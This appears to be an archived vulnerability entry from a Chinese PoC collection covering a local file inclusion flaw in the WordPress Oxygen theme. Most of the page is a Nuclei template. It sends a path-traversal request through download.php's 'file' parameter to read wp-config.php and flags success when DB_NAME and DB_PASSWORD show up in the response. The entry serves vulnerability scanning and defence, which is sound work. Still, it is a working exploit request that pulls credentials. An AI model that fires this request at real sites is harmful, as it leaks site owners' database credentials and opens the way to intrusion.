---
title: 'wp-oxygen-theme-lfi: WordPress Oxygen-Theme - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Oxygen-Theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-oxygen-theme-lfi.yaml
biupoc_url: https://poc.biu.life/ti/dZtlkZZY2P72SbaEvfbK_ReLCuXxyH1oJxpkP3J1OGLYEfv3Ddh0nssaX2Xl9BfWuGAeOowDIGKDGq3v0WAO1P6SUT42uRMrcTeB3HhbxsEc_94
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.9
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-oxygen-theme-lfi.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/delvelabs/vane/blob/master/data/theme_vulns.json
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
---

# wp-oxygen-theme-lfi: WordPress Oxygen-Theme - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dZtlkZZY2P72SbaEvfbK_ReLCuXxyH1oJxpkP3J1OGLYEfv3Ddh0nssaX2Xl9BfWuGAeOowDIGKDGq3v0WAO1P6SUT42uRMrcTeB3HhbxsEc_94) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Oxygen-Theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Oxygen-Theme has a local file inclusion vulnerability via the 'file' parameter of 'download.php'.

## PoC

```yaml
id: wp-oxygen-theme-lfi

info:
  name: WordPress Oxygen-Theme - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Oxygen-Theme has a local file inclusion vulnerability via the 'file' parameter of 'download.php'.
  reference:
    - https://cxsecurity.com/issue/WLB-2019030178
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: wordpress,wp-theme,lfi,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/themes/oxygen-theme/download.php?file=../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a441464b9d21300b37fbad9413c03b50cdd525884bc76b4990925fa4faa0e8d2022100a1d04e6c4a60f745eab5296d8dadf7708522b4cd0504f5612e78b3a1be103e64:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-oxygen-theme-lfi-wordpress-oxygen-theme-local-file-inclusion.yaml`](../../pocs/2025/2025_wp-oxygen-theme-lfi-wordpress-oxygen-theme-local-file-inclusion.yaml)


## 参考链接

- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.9
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-oxygen-theme-lfi.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/delvelabs/vane/blob/master/data/theme_vulns.json
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
